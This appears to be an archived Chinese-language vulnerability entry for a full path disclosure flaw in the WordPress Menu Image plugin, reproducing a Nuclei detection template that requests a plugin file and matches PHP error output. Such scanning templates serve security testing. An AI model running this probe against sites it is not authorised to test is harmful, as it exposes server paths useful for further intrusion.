---
title: 'wordpress-menu-image-fpd: WordPress Menu Image - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress
published: '2026-01-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-menu-image-fpd.yaml
biupoc_url: https://poc.biu.life/ti/R4q_zrLH2GkNsOfMN0j9TAwm5lrFU3NMqYwxHFTRL40r_k11yLUdNmbPYHRzHjphjIVoUSepc052BB-ch1sjty9Oeq4jpl1kaWkG-QXTEIsgOQO2ueo
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://github.com/projectdiscovery/nuclei-templates
- https://cve.imfht.com/poc_detail/6a23d271f0f4da903e739ef6af61da64c7e20143
---

# wordpress-menu-image-fpd: WordPress Menu Image - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/R4q_zrLH2GkNsOfMN0j9TAwm5lrFU3NMqYwxHFTRL40r_k11yLUdNmbPYHRzHjphjIVoUSepc052BB-ch1sjty9Oeq4jpl1kaWkG-QXTEIsgOQO2ueo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress
- **收录日期**：2026-01-09
- **PoC 状态**：Public

## 描述

WordPress Plugin Menu Image plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wordpress-menu-image-fpd

info:
  name: WordPress Menu Image - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin Menu Image plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/menu-image/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/plugins/menu-image"
  tags: wp,wordpress,wp-plugin,fpd,menu-image,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/menu-image/freemius/templates/checkout.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "menu-image")'
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:","failed to open stream")'
        condition: and
# digest: 4b0a004830460221008b0f2462bea7b1608728dacddbba0f63a762aad2de6bd8672d63900dc90cf535022100b4f691ba4f647c0c82fbb43b31dd3934c9bd23b0d5bf2c1bd26962903695d516:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wordpress-menu-image-fpd-wordpress-menu-image-full-path-disclosure.yaml`](../../pocs/2026/2026_wordpress-menu-image-fpd-wordpress-menu-image-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-menu-image-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://github.com/projectdiscovery/nuclei-templates
- https://cve.imfht.com/poc_detail/6a23d271f0f4da903e739ef6af61da64c7e20143
